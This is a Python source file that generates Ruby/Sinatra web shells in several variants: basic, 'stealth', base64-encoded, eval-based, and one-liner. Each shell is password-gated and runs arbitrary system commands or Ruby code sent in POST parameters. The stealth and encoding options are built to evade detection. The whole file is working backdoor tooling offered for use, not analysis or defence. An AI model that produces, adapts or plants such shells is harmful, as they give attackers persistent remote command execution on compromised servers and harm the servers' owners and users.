"""
Ruby web shell generator for Rails and Sinatra applications.
"""

import base64
import random

from .base_generator import BaseShellGenerator


class RubyShellGenerator(BaseShellGenerator):
    """Generate Ruby web shells."""

    def get_language_name(self) -> str:
        return "Ruby"

    def get_file_extension(self) -> str:
        return ".rb"

    def generate_basic_shell(self) -> str:
        """Generate a basic Ruby shell."""
        pass_var = self.var_names["pass"]
        cmd_var = self.var_names["cmd"]
        pass_hash = self._get_password_hash("md5")

        return f"""require 'sinatra'
require 'digest'

set :bind, '0.0.0.0'
set :port, 4567

post '/' do
  halt 404 unless params[:{pass_var}]

  pass_hash = Digest::MD5.hexdigest(params[:{pass_var}])
  halt 404 unless pass_hash == '{pass_hash}'

  if params[:{cmd_var}]
    begin
      result = `#{{params[:{cmd_var}]}}`
      result
    rescue => e
      e.message
    end
  else
    ''
  end
end
"""

    def generate_stealth_shell(self) -> str:
        """Generate a stealth Ruby shell."""
        pass_var = self.var_names["pass"]
        cmd_var = self.var_names["cmd"]
        hash_method = "SHA1" if self.obfuscation_level >= 2 else "MD5"
        pass_hash = self._get_password_hash(hash_method.lower())

        return f"""require 'sinatra'
require 'digest'
require 'open3'

set :bind, '0.0.0.0'
set :port, 4567

post '/' do
  halt 404 unless params[:{pass_var}]

  pass_hash = Digest::{hash_method}.hexdigest(params[:{pass_var}])
  halt(rand(400..499)) unless pass_hash == '{pass_hash}'

  if params[:{cmd_var}]
    begin
      stdout, stderr, status = Open3.capture3(params[:{cmd_var}])
      stdout + stderr
    rescue => e
      begin
        result = `#{{params[:{cmd_var}]}}`
        result
      rescue => ex
        ex.message
      end
    end
  else
    ''
  end
end
"""

    def generate_advanced_shell(self) -> str:
        """Generate advanced Ruby shell with encoding."""
        pass_var = self.var_names["pass"]
        cmd_var = self.var_names["cmd"]
        pass_hash = self._get_password_hash("sha256")

        return f"""require 'sinatra'
require 'digest'
require 'base64'
require 'open3'

set :bind, '0.0.0.0'
set :port, 4567

post '/' do
  halt 404 unless params[:{pass_var}]

  pass_hash = Digest::SHA256.hexdigest(params[:{pass_var}])
  halt 404 unless pass_hash == '{pass_hash}'

  if params[:{cmd_var}]
    begin
      cmd = Base64.decode64(params[:{cmd_var}])
      stdout, stderr, status = Open3.capture3(cmd)
      result = stdout + stderr
      Base64.encode64(result).gsub("\\n", '')
    rescue => e
      Base64.encode64(e.message).gsub("\\n", '')
    end
  else
    ''
  end
end
"""

    def generate_eval_shell(self) -> str:
        """Generate eval-based Ruby shell."""
        pass_var = self.var_names["pass"]
        cmd_var = self.var_names["cmd"]
        pass_hash = self._get_password_hash("md5")

        return f"""require 'sinatra'
require 'digest'

set :bind, '0.0.0.0'
set :port, 4567

post '/' do
  halt 404 unless params[:{pass_var}]

  pass_hash = Digest::MD5.hexdigest(params[:{pass_var}])
  halt 404 unless pass_hash == '{pass_hash}'

  if params[:{cmd_var}]
    begin
      result = eval(params[:{cmd_var}])
      result.to_s
    rescue => e
      e.message
    end
  else
    ''
  end
end
"""

    def generate_oneliner(self) -> str:
        """Generate one-liner Ruby shell."""
        pass_var = self.var_names["pass"]
        cmd_var = self.var_names["cmd"]
        pass_hash = self._get_password_hash("md5")

        return f"""require 'sinatra';require 'digest';post '/' do halt 404 unless params[:{pass_var}]&&Digest::MD5.hexdigest(params[:{pass_var}])=='{pass_hash}';params[:{cmd_var}]?`#{{params[:{cmd_var}]}}`:'';end"""
